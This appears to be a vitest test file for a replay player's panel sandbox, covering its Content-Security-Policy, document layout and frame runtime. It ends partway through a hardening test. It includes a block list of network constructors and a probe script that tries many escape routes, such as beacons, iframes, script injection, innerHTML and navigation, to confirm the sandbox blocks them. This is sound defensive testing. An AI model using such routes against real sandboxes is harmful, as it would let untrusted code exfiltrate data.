// The panel sandbox (RFC 0007 phase 4), unit half: the policy strings, the
// document layout, and the runtime that executes in the frame, driven in a node
// `vm` with a fake window. What a vm cannot prove, that a real browser enforces
// the policy and the sandbox, is the replay player keystone's job.

import { createHash } from "node:crypto";
import { createContext, runInContext } from "node:vm";
import { describe, expect, it } from "vitest";
import { parsePanelManifest, type PanelManifest } from "./panel-manifest.js";
import {
  buildPanelDocument,
  hashSource,
  PANEL_CHANNEL,
  PANEL_SANDBOX,
  panelCsp,
  PLAYER_PAGE_POLICY,
  tierSatisfies,
} from "./player/panels/panel-sandbox.js";
import { sha256Base64, sha256Hex } from "./sha256.js";

function manifest(overrides: Record<string, unknown> = {}): PanelManifest {
  const result = parsePanelManifest({
    manifestVersion: 1,
    id: "probe",
    title: "Probe",
    version: "1.0.0",
    data: { eventTypes: ["console/message"], minTier: "actions" },
    extensionPoints: ["list", "playhead-marker", "seek-on-select"],
    entry: { script: "registerPanel({ id: 'probe', mount() {} });", style: ".x { color: red; }" },
    ...overrides,
  });
  if (!result.ok) throw new Error(result.errors.join("; "));
  return result.manifest;
}

function directives(csp: string): Map<string, string> {
  return new Map(
    csp.split(";").map((part) => {
      const [name = "", ...rest] = part.trim().split(/\s+/);
      return [name, rest.join(" ")] as const;
    }),
  );
}

const HASH_A = hashSource("a");
const HASH_B = hashSource("b");

/** The text of each inline script and style, as the HTML parser reads it. */
function inline(doc: string, tag: "script" | "style"): string[] {
  return [...doc.matchAll(new RegExp(`<${tag}>([\\s\\S]*?)</${tag}>`, "g"))].map((m) => m[1] ?? "");
}

describe("sha256", () => {
  it("matches node's sha256 for every padding length and for non-ascii text", () => {
    const samples = [
      "",
      "a",
      "abc",
      "x".repeat(55),
      "x".repeat(56),
      "x".repeat(63),
      "x".repeat(64),
    ];
    samples.push("x".repeat(1000), "héllo € \u{1F600}");
    for (const text of samples) {
      const hash = createHash("sha256").update(text, "utf8");
      expect(sha256Hex(text), JSON.stringify(text.slice(0, 8))).toBe(hash.copy().digest("hex"));
      expect(sha256Base64(text)).toBe(hash.digest("base64"));
    }
  });
});

describe("panel CSP", () => {
  const csp = directives(panelCsp([HASH_A, HASH_B], [HASH_A]));

  it("allows inline scripts and styles by hash only, and has no nonce", () => {
    expect(csp.get("script-src")).toBe(`${HASH_A} ${HASH_B}`);
    expect(csp.get("style-src")).toBe(HASH_A);
    expect(panelCsp([HASH_A], [HASH_A])).not.toContain("nonce");
  });

  it("denies everything else by default, including every network directive", () => {
    expect(csp.get("default-src")).toBe("'none'");
    for (const name of [
      "connect-src",
      "frame-src",
      "object-src",
      "worker-src",
      "manifest-src",
      "form-action",
      "base-uri",
    ]) {
      expect(csp.get(name), name).toBe("'none'");
    }
  });

  it("turns on Trusted Types for scripts with no policy allowed, and blocks WebRTC", () => {
    expect(csp.get("require-trusted-types-for")).toBe("'script'");
    expect(csp.get("trusted-types")).toBe("'none'");
    expect(csp.get("webrtc")).toBe("'block'");
  });

  it("lets a panel draw with data: images, fonts and media and nothing remote", () => {
    expect(csp.get("img-src")).toBe("data:");
    expect(csp.get("font-src")).toBe("data:");
    expect(csp.get("media-src")).toBe("data:");
  });

  it("has no way to run string code or inline script without a hash", () => {
    const text = panelCsp([HASH_A], [HASH_A]);
    const loose = ["unsafe-eval", "unsafe-inline", "wasm-unsafe-eval", "unsafe-hashes"];
    loose.push("strict-dynamic", "*", "http:", "https:", "blob:");
    for (const source of loose) expect(text, source).not.toContain(source);
  });

  it("closes style-src with no panel style, and refuses a source that is not a hash", () => {
    expect(directives(panelCsp([HASH_A], [])).get("style-src")).toBe("'none'");
    for (const bad of [
      "'unsafe-inline'",
      "'nonce-AAAAAAAAAAAAAAAAAAAAAA'",
      "*",
      "'sha256-short'",
    ]) {
      expect(() => panelCsp([bad], [HASH_A])).toThrow(/sha256/);
    }
    expect(() => panelCsp([], [])).toThrow(/sha256/);
  });
});

describe("panel document", () => {
  const doc = buildPanelDocument({ manifest: manifest() });

  it("carries the policy as the first element after the charset, ahead of every script and style", () => {
    const meta = doc.indexOf('http-equiv="Content-Security-Policy"');
    expect(meta).toBeGreaterThan(0);
    expect(meta).toBeLessThan(doc.indexOf("<style"));
    expect(meta).toBeLessThan(doc.indexOf("<script"));
  });

  it("names the hash of each inline script and style, matching the text the page holds", () => {
    const csp = directives(/content="([^"]+)"/.exec(doc)?.[1] ?? "");
    const scripts = inline(doc, "script");
    const styles = inline(doc, "style");
    expect(scripts).toHaveLength(2);
    expect(styles).toHaveLength(2);
    expect(csp.get("script-src")).toBe(scripts.map(hashSource).join(" "));
    expect(csp.get("style-src")).toBe(styles.map(hashSource).join(" "));
  });

  it("has no nonce on the page, so there is nothing for a panel to copy onto a script it injects", () => {
    expect(doc).not.toMatch(/nonce=|'nonce-/i);
  });

  it("has only hashed inline script and style elements, with no attributes", () => {
    const tags = doc.match(/<(?:script|style)\b[^>]*>/g) ?? [];
    expect(tags).toEqual(["<style>", "<style>", "<script>", "<script>"]);
  });

  it("has no src, href, import or inline event handler", () => {
    const markup = doc
      .replace(/<script[\s\S]*?<\/script>/g, "")
      .replace(/<style[\s\S]*?<\/style>/g, "");
    expect(markup).not.toMatch(/\s(?:src|href|srcset|action|formaction|on[a-z]+)\s*=/i);
  });

  it("runs the runtime before the panel script, and the panel script is the manifest's text", () => {
    const scripts = inline(doc, "script");
    expect(scripts[0]).toContain("registerPanel");
    expect(scripts[1]).toBe("registerPanel({ id: 'probe', mount() {} });");
  });

  it("hashes the text the parser yields: carriage returns and NUL are normalised first", () => {
    const html = buildPanelDocument({
      manifest: manifest({ entry: { script: "var a = 1;\r\nvar b = 2;\rvar c = '\u0000';" } }),
    });
    const script = inline(html, "script")[1] ?? "";
    expect(script).toBe("var a = 1;\nvar b = 2;\nvar c = '�';");
    expect(html).toContain(hashSource(script));
  });

  it("escapes a title instead of letting it open a tag", () => {
    const html = buildPanelDocument({ manifest: manifest({ title: "a<b>&c" }) });
    expect(html).toContain("<title>a&lt;b&gt;&amp;c</title>");
  });

  it("neutralises an html comment opener in the script and the style", () => {
    const html = buildPanelDocument({
      manifest: manifest({
        entry: { script: "var a = '<!--';", style: "/* <!-- */ .x { color: red; }" },
      }),
    });
    expect(html).not.toContain("<!--");
  });

  it("omits the panel style element when the manifest has none", () => {
    const html = buildPanelDocument({
      manifest: manifest({ entry: { script: "registerPanel({});" } }),
    });
    expect(inline(html, "style")).toHaveLength(1);
    const csp = directives(/content="([^"]+)"/.exec(html)?.[1] ?? "");
    expect(csp.get("style-src")).toBe(hashSource(inline(html, "style")[0] ?? ""));
  });

  it("passes the declared extension points to the runtime and nothing else", () => {
    const some = buildPanelDocument({ manifest: manifest({ extensionPoints: ["list"] }) });
    expect(some).toContain(`{"channel":${PANEL_CHANNEL},"seek":false,"marker":false}`);
    expect(doc).toContain(`{"channel":${PANEL_CHANNEL},"seek":true,"marker":true}`);
  });
});

describe("frame attributes and player policy", () => {
  it("gives the frame allow-scripts and no other sandbox token", () => {
    expect(PANEL_SANDBOX).toBe("allow-scripts");
  });

  it("restricts frame navigation to about: and form submission to nothing", () => {
    expect(PLAYER_PAGE_POLICY).toContain("frame-src about:; form-action 'none'");
    expect(PLAYER_PAGE_POLICY).toContain("base-uri about:");
  });

  it("exposes dark and light theme CSS tokens in BASE_STYLE with no remote or external references", () => {
    const html = buildPanelDocument({ manifest: manifest() });
    const baseStyle = inline(html, "style")[0] ?? "";
    for (const token of [
      "--bg:",
      "--panel:",
      "--raised:",
      "--hover:",
      "--selected:",
      "--press:",
      "--current:",
      "--line:",
      "--line-control:",
      "--fg:",
      "--dim:",
      "--accent:",
      "--pass:",
      "--warn:",
      "--fail:",
      "--font-sans:",
      "--font-mono:",
      "--text:",
      "--text-small:",
    ]) {
      expect(baseStyle, token).toContain(token);
    }
    expect(baseStyle).toContain("@media (prefers-color-scheme: light)");
    expect(baseStyle).not.toMatch(/url\(|@import|https?:|#fff\b|#000\b/i);
  });

  it("lets the player page load nothing from a host", () => {
    const directives = PLAYER_PAGE_POLICY.split("; ").map((d) => d.split(" "));
    expect(directives[0]).toEqual(["default-src", "'none'"]);
    const sources = new Set(directives.flatMap((d) => d.slice(1)));
    expect([...sources].sort()).toEqual(["'none'", "'unsafe-inline'", "about:", "blob:", "data:"]);
  });
});

describe("tierSatisfies", () => {
  it("orders the tiers and treats an unknown artifact tier as satisfied", () => {
    expect(tierSatisfies("actions", "actions")).toBe(true);
    expect(tierSatisfies("actions", "replay")).toBe(false);
    expect(tierSatisfies("replay", "replay")).toBe(true);
    expect(tierSatisfies("replay", "reexecutable")).toBe(false);
    expect(tierSatisfies("reexecutable", "actions")).toBe(true);
    expect(tierSatisfies(undefined, "reexecutable")).toBe(true);
  });
});

// ── The runtime, executed ───────────────────────────────────────────────────

interface Posted {
  message: Record<string, unknown>;
  target: string;
}

class FakeElement {
  closestNode: FakeElement | null = null;
  dataset: Record<string, string> = {};
}

interface Frame {
  context: Record<string, unknown>;
  parent: { postMessage(message: Record<string, unknown>, target: string): void };
  posted: Posted[];
  windowHandlers: Map<string, Array<(ev: unknown) => void>>;
  documentHandlers: Map<string, Array<(ev: unknown) => void>>;
  send(data: unknown, source?: unknown): void;
  click(node: unknown): void;
}

/** The two inline scripts of a built document, run in a vm that stands in for
 *  the frame: a `window` with a parent, and just enough of a `document`. */
function runFrame(
  m: PanelManifest,
  root: unknown = { id: "root" },
  extra: {
    globals?: Record<string, unknown>;
    documentProto?: object;
    before?: (context: Record<string, unknown>) => void;
    tolerate?: boolean;
  } = {},
): Frame {
  const html = buildPanelDocument({ manifest: m });
  const scripts = [...html.matchAll(/<script[^>]*>([\s\S]*?)<\/script>/g)].map((x) => x[1] ?? "");
  const posted: Posted[] = [];
  const parent = {
    postMessage(message: Record<string, unknown>, target: string): void {
      posted.push({ message, target });
    },
  };
  const windowHandlers = new Map<string, Array<(ev: unknown) => void>>();
  const documentHandlers = new Map<string, Array<(ev: unknown) => void>>();
  const on =
    (store: Map<string, Array<(ev: unknown) => void>>) =>
    (type: string, fn: (ev: unknown) => void) => {
      store.set(type, [...(store.get(type) ?? []), fn]);
    };
  const context: Record<string, unknown> = {
    parent,
    Element: FakeElement,
    document: Object.assign(Object.create(extra.documentProto ?? null) as object, {
      readyState: "complete",
      getElementById: (id: string) => (id === "root" ? root : null),
      addEventListener: on(documentHandlers),
    }),
    ...extra.globals,
  };
  context.window = context;
  context.addEventListener = on(windowHandlers);
  // A browser that is told to stop parsing never reaches the scripts after it.
  let halted = false;
  const userStop = context.stop as (() => void) | undefined;
  context.stop = () => {
    halted = true;
    userStop?.();
  };
  createContext(context);
  extra.before?.(context);
  for (const script of scripts) {
    if (halted) break;
    try {
      runInContext(script, context);
    } catch (err) {
      if (!extra.tolerate) throw err;
    }
  }
  return {
    context,
    parent,
    posted,
    windowHandlers,
    documentHandlers,
    send(data, source = parent) {
      for (const fn of windowHandlers.get("message") ?? []) fn({ data, source });
    },
    click(node) {
      for (const fn of documentHandlers.get("click") ?? []) fn({ target: node });
    },
  };
}

const msg = (extra: Record<string, unknown>): Record<string, unknown> => ({
  browxPanel: PANEL_CHANNEL,
  ...extra,
});

function mountingManifest(
  script: string,
  extensionPoints = ["list", "playhead-marker", "seek-on-select"],
): PanelManifest {
  return manifest({ extensionPoints, entry: { script } });
}

describe("the runtime in the frame", () => {
  it("announces itself once the document has loaded, to the parent, on the channel", () => {
    const frame = runFrame(mountingManifest("registerPanel({ mount() {} });"));
    expect(frame.posted).toHaveLength(1);
    expect(frame.posted[0]?.message).toEqual(msg({ kind: "ready" }));
  });

  it("mounts with only the events the host sent, filtered by range, and a frozen api", () => {
    const frame = runFrame(
      mountingManifest(`registerPanel({ mount(root, api) {
        root.seen = {
          all: api.events('console/message').map((e) => e.t),
          windowed: api.events('console/message', { from: 20, to: 30 }).map((e) => e.t),
          undeclared: api.events('net/response').length,
          frozen: Object.isFrozen(api),
          duration: api.duration,
          tier: api.tier,
          playhead: api.playhead(),
        };
      } });`),
    );
    frame.send(
      msg({
        kind: "init",
        events: { "console/message": [{ t: 10 }, { t: 20 }, { t: 30 }, { t: 40 }] },
        duration: 99,
        tier: "replay",
        playhead: 15,
      }),
    );
    const root = (
      frame.context.document as { getElementById(id: string): { seen?: unknown } }
    ).getElementById("root");
    expect(root.seen).toEqual({
      all: [10, 20, 30, 40],
      windowed: [20, 30],
      undeclared: 0,
      frozen: true,
      duration: 99,
      tier: "replay",
      playhead: 15,
    });
  });

  it("ignores a message from any window but its parent, and one without the channel", () => {
    const frame = runFrame(
      mountingManifest("registerPanel({ mount(root) { root.mounted = true; } });"),
    );
    frame.send(msg({ kind: "init", events: {}, duration: 1 }), { other: true });
    frame.send({ kind: "init", events: {}, duration: 1 });
    frame.send(null);
    const root = (
      frame.context.document as { getElementById(id: string): { mounted?: boolean } }
    ).getElementById("root");
    expect(root.mounted).toBeUndefined();
    frame.send(msg({ kind: "init", events: {}, duration: 1 }));
    expect(root.mounted).toBe(true);
  });

  it("delivers a seek to onSeek handlers when playhead-marker is declared", () => {
    const frame = runFrame(
      mountingManifest(
        "registerPanel({ mount(root, api) { root.t = []; api.onSeek((t) => root.t.push(t)); } });",
      ),
    );
    frame.send(msg({ kind: "init", events: {}, duration: 100 }));
    frame.send(msg({ kind: "seek", t: 12 }));
    frame.send(msg({ kind: "seek", t: 34 }));
    const root = (
      frame.context.document as { getElementById(id: string): { t?: number[] } }
    ).getElementById("root");
    expect(root.t).toEqual([12, 34]);
  });

  it("refuses onSeek and seekTo that the manifest did not declare, and reports the throw", () => {
    const frame = runFrame(
      mountingManifest("registerPanel({ mount(root, api) { api.onSeek(() => {}); } });", ["list"]),
    );
    frame.send(msg({ kind: "init", events: {}, duration: 1 }));
    const error = frame.posted.find((p) => p.message.kind === "error")?.message;
    expect(error?.what).toBe("open");
    expect(error?.message).toBe("this panel did not declare the playhead-marker extension point");

    const seeker = runFrame(
      mountingManifest("registerPanel({ mount(root, api) { api.seekTo(5); } });", ["list"]),
    );
    seeker.send(msg({ kind: "init", events: {}, duration: 1 }));
    expect(seeker.posted.find((p) => p.message.kind === "error")?.message.message).toBe(
      "this panel did not declare the seek-on-select extension point",
    );
  });

  it("asks the host to seek on seekTo and on a click on a [data-t] element, only when declared", () => {
    const frame = runFrame(
      mountingManifest("registerPanel({ mount(root, api) { root.api = api; } });"),
    );
    frame.send(msg({ kind: "init", events: {}, duration: 1 }));
    const root = (
      frame.context.document as {
        getElementById(id: string): { api?: { seekTo(t: number): void } };
      }
    ).getElementById("root");
    root.api?.seekTo(42);
    root.api?.seekTo(Number.NaN);
    const row = new FakeElement();
    row.dataset.t = "77";
    const child = new FakeElement();
    (child as unknown as { closest(sel: string): FakeElement | null }).closest = () => row;
    frame.click(child);
    const seeks = frame.posted.filter((p) => p.message.kind === "seek-to").map((p) => p.message.t);
    expect(seeks).toEqual([42, 77]);

    // Without seek-on-select there is no click listener at all.
    const quiet = runFrame(mountingManifest("registerPanel({ mount() {} });", ["list"]));
    expect(quiet.documentHandlers.get("click")).toBeUndefined();
  });

  it("reports a panel that never registered, and one whose mount throws", () => {
    const silent = runFrame(mountingManifest("var nothing = 1;"));
    silent.send(msg({ kind: "init", events: {}, duration: 1 }));
    expect(silent.posted.find((p) => p.message.kind === "error")?.message.message).toContain(
      "did not call registerPanel",
    );

    const throwing = runFrame(
      mountingManifest("registerPanel({ mount() { throw new Error('boom'); } });"),
    );
    throwing.send(msg({ kind: "init", events: {}, duration: 1 }));
    expect(throwing.posted.find((p) => p.message.kind === "error")?.message).toMatchObject({
      what: "open",
      message: "boom",
    });
  });

  it("keeps the first registerPanel and cannot be redefined by the panel script", () => {
    const frame = runFrame(
      mountingManifest(`
        registerPanel({ mount(root) { root.which = 'first'; } });
        registerPanel({ mount(root) { root.which = 'second'; } });
        try { Object.defineProperty(window, 'registerPanel', { value: () => {} }); } catch (e) { globalThis.redefineThrew = true; }
      `),
    );
    frame.send(msg({ kind: "init", events: {}, duration: 1 }));
    const root = (
      frame.context.document as { getElementById(id: string): { which?: string } }
    ).getElementById("root");
    expect(root.which).toBe("first");
    expect(frame.context.redefineThrew).toBe(true);
  });

  it("reports a script error and an unhandled rejection to the host", () => {
    const frame = runFrame(mountingManifest("registerPanel({ mount() {} });"));
    for (const fn of frame.windowHandlers.get("error") ?? [])
      fn({ error: runInContext("new Error('late')", frame.context), message: "late" });
    for (const fn of frame.windowHandlers.get("unhandledrejection") ?? []) fn({ reason: "nope" });
    const errors = frame.posted
      .filter((p) => p.message.kind === "error")
      .map((p) => p.message.message);
    expect(errors).toEqual(["late", "nope"]);
  });

  it("posts to the parent with a wildcard target, because the frame and a file page share no origin", () => {
    const frame = runFrame(mountingManifest("registerPanel({ mount() {} });"));
    expect(frame.posted.every((p) => p.target === "*")).toBe(true);
  });

  it("returns empty arrays for prototype keys passed to api.events()", () => {
    const frame = runFrame(
      mountingManifest(`registerPanel({ mount(root, api) {
        root.protoCheck = {
          toString: api.events('toString'),
          constructor: api.events('constructor'),
          proto: api.events('__proto__'),
        };
      } });`),
    );
    frame.send(msg({ kind: "init", events: {}, duration: 10 }));
    const root = (
      frame.context.document as { getElementById(id: string): { protoCheck?: unknown } }
    ).getElementById("root");
    expect(root.protoCheck).toEqual({ toString: [], constructor: [], proto: [] });
  });
});

describe("runtime hardening", () => {
  const CONSTRUCTORS = [
    "RTCPeerConnection",
    "webkitRTCPeerConnection",
    "RTCDataChannel",
    "WebTransport",
    "EventSource",
    "WebSocket",
    "Worker",
    "SharedWorker",
  ];

  /** A browser stand-in: the prototypes the runtime hardens, with enough
   *  behaviour to tell a guarded call from an open one. Every class is fresh per
   *  call, because the runtime locks what it wraps for good. */
  function browser(): {
    globals: Record<string, unknown>;
    documentProto: object;
    observed: unknown[];
    element: (localName: string, attributes?: string[], descendants?: object[]) => object;
  } {
    const observed: unknown[] = [];
    class Node_ {
      localName = "div";
      attributes: Array<{ name: string }> = [];
      descendants: object[] = [];
      cloneNode(): El {
        return element(
          this.localName,
          this.attributes.map((a) => a.name),
          this.descendants,
        );
      }
    }
    class El extends Node_ {
      closestNode: El | null = null;
      dataset: Record<string, string> = {};
      querySelectorAll(): object[] {
        return this.descendants;
      }
      setAttribute(): void {}
      setAttributeNS(): void {}
      toggleAttribute(): boolean {
        return true;
      }
      setAttributeNode(): void {}
      setAttributeNodeNS(): void {}
      insertAdjacentHTML(): void {}
      setHTMLUnsafe(): void {}
      setHTML(): void {}
      attachShadow(): object {
        return {};
      }
    }
    const element = (
      localName: string,
      attributes: string[] = [],
      descendants: object[] = [],
    ): El =>
      Object.assign(new El(), {
        localName: localName.toLowerCase(),
        attributes: attributes.map((name) => ({ name })),
        descendants,
      });

    class HTMLScriptElement_ {}
    const accessor = (proto: object, key: string): void => {
      Object.defineProperty(proto, key, {
        configurable: true,
        get: () => "",
        set: () => undefined,
      });
    };
    accessor(HTMLScriptElement_.prototype, "src");
    accessor(HTMLScriptElement_.prototype, "integrity");
    class HTMLLinkElement_ {}
    accessor(HTMLLinkElement_.prototype, "integrity");
    class HTMLTemplateElement_ {}
    Object.defineProperty(HTMLTemplateElement_.prototype, "content", {
      configurable: true,
      get: () => {
        const fragment = {
          removed: [] as string[],
          querySelectorAll: (): object[] => [
            { localName: "iframe", attributes: [], remove: () => fragment.removed.push("iframe") },
            {
              localName: "script",
              attributes: [{ name: "src" }],
              remove: () => fragment.removed.push("script"),
            },
            {
              localName: "p",
              attributes: [{ name: "onclick" }],
              remove: () => fragment.removed.push("p"),
            },
            { localName: "b", attributes: [], remove: () => fragment.removed.push("b") },
          ],
        };
        return fragment;
      },
    });
    accessor(El.prototype, "innerHTML");
    accessor(El.prototype, "outerHTML");
    class ShadowRoot_ {
      setHTMLUnsafe(): void {}
      setHTML(): void {}
    }
    accessor(ShadowRoot_.prototype, "innerHTML");
    const dirty = element("script", ["src"]);
    class Range_ {
      createContextualFragment(): object {
        return {};
      }
      cloneContents(): object {
        return { querySelectorAll: () => [dirty] };
      }
      extractContents(): object {
        return { querySelectorAll: () => [dirty] };
      }
    }
    class DOMParser_ {
      parseFromString(): object {
        return {};
      }
    }
    class XSLTProcessor_ {
      transformToFragment(): object {
        return {};
      }
      transformToDocument(): object {
        return {};
      }
    }
    class Document_ {
      static parseHTMLUnsafe(): object {
        return {};
      }
    }
    class Navigation_ {
      navigate(): void {}
      reload(): void {}
      traverseTo(): void {}
      back(): void {}
      forward(): void {}
    }
    class HTMLFormElement_ {
      submit(): void {}
      requestSubmit(): void {}
    }
    accessor(HTMLFormElement_.prototype, "action");
    class HTMLAnchorElement_ {}
    accessor(HTMLAnchorElement_.prototype, "href");
    class HTMLAreaElement_ {}
    accessor(HTMLAreaElement_.prototype, "href");
    class HTMLButtonElement_ {}
    accessor(HTMLButtonElement_.prototype, "formAction");
    class HTMLInputElement_ {}
    accessor(HTMLInputElement_.prototype, "formAction");
    class NamedNodeMap_ {
      setNamedItem(): void {}
      setNamedItemNS(): void {}
    }
    class MutationObserver_ {
      observe(target: unknown): void {
        observed.push(target);
      }
    }
    const globals: Record<string, unknown> = {
      Element: El,
      navigator: Object.create({ sendBeacon: () => true }) as object,
      Node: Node_,
      Document: Document_,
      HTMLScriptElement: HTMLScriptElement_,
      HTMLLinkElement: HTMLLinkElement_,
      HTMLTemplateElement: HTMLTemplateElement_,
      ShadowRoot: ShadowRoot_,
      Range: Range_,
      DOMParser: DOMParser_,
      XSLTProcessor: XSLTProcessor_,
      NamedNodeMap: NamedNodeMap_,
      Navigation: Navigation_,
      HTMLFormElement: HTMLFormElement_,
      HTMLAnchorElement: HTMLAnchorElement_,
      HTMLAreaElement: HTMLAreaElement_,
      HTMLButtonElement: HTMLButtonElement_,
      HTMLInputElement: HTMLInputElement_,
      open: () => ({}),
      MutationObserver: MutationObserver_,
      stop: () => undefined,
    };
    for (const name of CONSTRUCTORS) {
      globals[name] = function Native(): void {
        /* stands in for the browser's constructor */
      };
    }
    const documentProto = {
      createElement: (tag: string) => element(tag),
      createElementNS: (_ns: string, qualified: string) =>
        element(qualified.split(":").pop() ?? ""),
      importNode: (node: unknown) => node,
      adoptNode: (node: unknown) => node,
      createAttribute: (name: string) => ({ name }),
      createAttributeNS: (_ns: string, name: string) => ({ name }),
      write: () => undefined,
      writeln: () => undefined,
      open: () => undefined,
      execCommand: () => true,
    };
    return { globals, documentProto, observed, element };
  }

  /** A panel script that runs at load, tries each route, and leaves the tally
   *  on the window for the test to read. */
  const PROBE = `
    var out = {};
    var step = function (name, fn) {
      try { fn(); out[name] = 'allowed'; } catch (e) { out[name] = 'blocked'; }
    };
    ${JSON.stringify(CONSTRUCTORS)}.forEach(function (name) {
      step(name, function () { new window[name](); });
    });
    step('reassigned', function () { window.WebSocket = function () {}; new window.WebSocket(); });
    out.beacon = navigator['send' + 'Beacon']('x', 'y');
    ['link', 'iframe', 'frame', 'frameset', 'object', 'embed', 'base', 'meta', 'META'].forEach(function (tag) {
      step(tag, function () { document.createElement(tag); });
    });
    step('upper', function () { document.createElement('IFRAME'); });
    step('options', function () { document.createElement('iframe', {}); });
    step('prefixed', function () { document.createElementNS('http://www.w3.org/1999/xhtml', 'h:iframe'); });
    step('svgLink', function () { document.createElementNS('ns', 'LINK'); });
    step('clone', function () { frameInMarkup.cloneNode(); });
    step('import', function () { document.importNode(frameInMarkup); });
    step('cloneScript', function () { scriptInMarkup.cloneNode(true); });
    step('importScript', function () { document.importNode(scriptInMarkup, true); });
    step('adoptScript', function () { document.adoptNode(scriptInMarkup); });
    step('importScriptDeep', function () { document.importNode(wrapperInMarkup, true); });
    step('cloneScriptDeep', function () { wrapperInMarkup.cloneNode(true); });
    step('importOnclick', function () { document.importNode(handlerInMarkup, true); });
    step('importSrcdoc', function () { document.importNode(srcdocInMarkup, true); });
    step('importIntegrity', function () { document.importNode(integrityInMarkup, true); });
    step('rangeClone', function () { new Range().cloneContents(); });
    step('rangeExtract', function () { new Range().extractContents(); });
    step('cloneBenign', function () { benignInMarkup.cloneNode(true); });
    step('importBenign', function () { document.importNode(benignInMarkup, true); });
    step('template', function () { window.__template = new HTMLTemplateElement().content.removed; });
    step('div', function () { out.divTag = document.createElement('div').localName; });
    step('integrityAttr', function () { document.createElement('div').setAttribute('integrity', 'sha256-x'); });
    step('integrityNS', function () { document.createElement('div').setAttributeNS(null, 'integrity', 'x'); });
    step('integrityNode', function () { document.createElement('div').setAttributeNode({ name: 'integrity' }); });
    step('integrityNamed', function () { new NamedNodeMap().setNamedItem({ name: 'integrity' }); });
    step('integrityCreate', function () { document.createAttribute('Integrity'); });
    step('srcCreate', function () { document.createAttribute('src'); });
    step('srcCreateNS', function () { document.createAttributeNS(null, 'SRC'); });
    step('srcNamed', function () { new NamedNodeMap().setNamedItem({ name: 'src' }); });
    step('srcNamedNS', function () { new NamedNodeMap().setNamedItemNS({ name: 'src' }); });
    step('classCreate', function () { document.createAttribute('class'); });
    step('scriptSrcAttr', function () { document.createElement('script').setAttribute('src', 'x'); });
    step('scriptSrcToggle', function () { document.createElement('script').toggleAttribute('src', true); });
    step('imgSrcAttr', function () { document.createElement('img').setAttribute('src', 'data:,'); });
    step('scriptSrcProp', function () { new HTMLScriptElement().src = 'x'; });
    step('scriptIntegrityProp', function () { new HTMLScriptElement().integrity = 'x'; });
    step('linkIntegrityProp', function () { new HTMLLinkElement().integrity = 'x'; });
    step('innerHTML', function () { document.createElement('div').innerHTML = '<b>x</b>'; });
    step('outerHTML', function () { document.createElement('div').outerHTML = '<b>x</b>'; });
    step('insertAdjacentHTML', function () { document.createElement('div').insertAdjacentHTML('beforeend', 'x'); });
    step('setHTMLUnsafe', function () { document.createElement('div').setHTMLUnsafe('x'); });
    step('setHTML', function () { document.createElement('div').setHTML('x'); });
    step('shadowSetHTMLUnsafe', function () { new ShadowRoot().setHTMLUnsafe('x'); });
    step('shadowSetHTML', function () { new ShadowRoot().setHTML('x'); });
    step('shadowInnerHTML', function () { new ShadowRoot().innerHTML = 'x'; });
    step('parseHTMLUnsafe', function () { Document.parseHTMLUnsafe('x'); });
    step('contextualFragment', function () { new Range().createContextualFragment('x'); });
    step('parseFromString', function () { new DOMParser().parseFromString('x', 'text/html'); });
    step('xsltFragment', function () { new XSLTProcessor().transformToFragment(); });
    step('xsltDocument', function () { new XSLTProcessor().transformToDocument(); });
    step('write', function () { document.write('x'); });
    step('writeln', function () { document.writeln('x'); });
    step('open', function () { document.open(); });
    step('execInsertHTML', function () { document.execCommand('insertHTML', false, '<b>x</b>'); });
    step('execInsertText', function () { document.execCommand('insertText', false, 'x'); });
    step('windowOpen', function () { window.open('x'); });
    ['navigate', 'reload', 'traverseTo', 'back', 'forward'].forEach(function (key) {
      step('navigation.' + key, function () { new Navigation()[key]('x'); });
    });
    step('formSubmit', function () { new HTMLFormElement().submit(); });
    step('formRequestSubmit', function () { new HTMLFormElement().requestSubmit(); });
    step('formActionProp', function () { new HTMLFormElement().action = 'x'; });
    step('anchorHrefProp', function () { new HTMLAnchorElement().href = 'x'; });
    step('areaHrefProp', function () { new HTMLAreaElement().href = 'x'; });
    step('buttonFormActionProp', function () { new HTMLButtonElement().formAction = 'x'; });
    step('inputFormActionProp', function () { new HTMLInputElement().formAction = 'x'; });
    step('hrefAttr', function () { document.createElement('a').setAttribute('href', 'ht' + 'tp://x'); });
    step('hrefAttrNS', function () { document.createElement('a').setAttributeNS(null, 'href', 'x'); });
    step('actionAttr', function () { document.createElement('form').setAttribute('action', 'x'); });
    step('formactionAttr', function () { document.createElement('button').setAttribute('formaction', 'x'); });
    step('pingAttr', function () { document.createElement('a').setAttribute('ping', 'x'); });
    step('hrefToggle', function () { document.createElement('a').toggleAttribute('href', true); });
    step('hrefCreate', function () { document.createAttribute('href'); });
    step('fragmentHref', function () { document.createElement('a').setAttribute('href', '#row'); });
    step('shadow', function () { document.createElement('div').attachShadow({ mode: 'open' }); });
    window.__out = out;
  `;

  function probe(): { out: Record<string, unknown>; removed: unknown; observed: unknown[] } {
    const { globals, documentProto, observed, element } = browser();
    globals.frameInMarkup = element("iframe");
    globals.scriptInMarkup = element("script", ["src"]);
    globals.wrapperInMarkup = element("div", [], [element("script", ["integrity"])]);
    globals.handlerInMarkup = element("button", ["onclick"]);
    globals.srcdocInMarkup = element("p", ["srcdoc"]);
    globals.integrityInMarkup = element("p", ["integrity"]);
    globals.benignInMarkup = element("div", ["class", "data-t"], [element("span", ["class"])]);
    const frame = runFrame(mountingManifest(PROBE), undefined, { globals, documentProto });
    const tally = runInContext("JSON.stringify(window.__out)", frame.context) as string;
    return {
      out: JSON.parse(tally) as Record<string, unknown>,
      removed: runInContext("JSON.stringify(window.__template)", frame.context),
      observed,
    };
  }

  const expectBlocked = (out: Record<string, unknown>, names: string[]): void => {
    for (const name of names) expect(out[name], name).toBe("blocked");
  };

  it("takes away every network constructor before the panel script runs, and keeps them gone", () => {
    const { out } = probe();
    for (const name of CONSTRUCTORS) expect(out[name], name).toBe("blocked");
    expect(out.reassigned).toBe("blocked");
  });

  it("makes sendBeacon report that nothing was queued", () => {
    expect(probe().out.beacon).toBe(false);
  });

  it("refuses a blocked element however it is named, built or copied, and builds the rest", () => {
    const { out } = probe();
    expectBlocked(out, [
      "link",
      "iframe",
      "frame",
      "frameset",
      "object",
      "embed",
      "base",
      "meta",
      "META",
      "upper",
      "options",
      "prefixed",
      "svgLink",
      "clone",
      "import",
    ]);
    expect(out.divTag).toBe("div");
  });

  it("refuses a parsed script, handler, srcdoc or integrity element cloned, imported or adopted, at any depth", () => {
    const { out } = probe();
    expectBlocked(out, [
      "cloneScript",
      "importScript",
      "adoptScript",
      "importScriptDeep",
      "cloneScriptDeep",
      "importOnclick",
      "importSrcdoc",
      "importIntegrity",
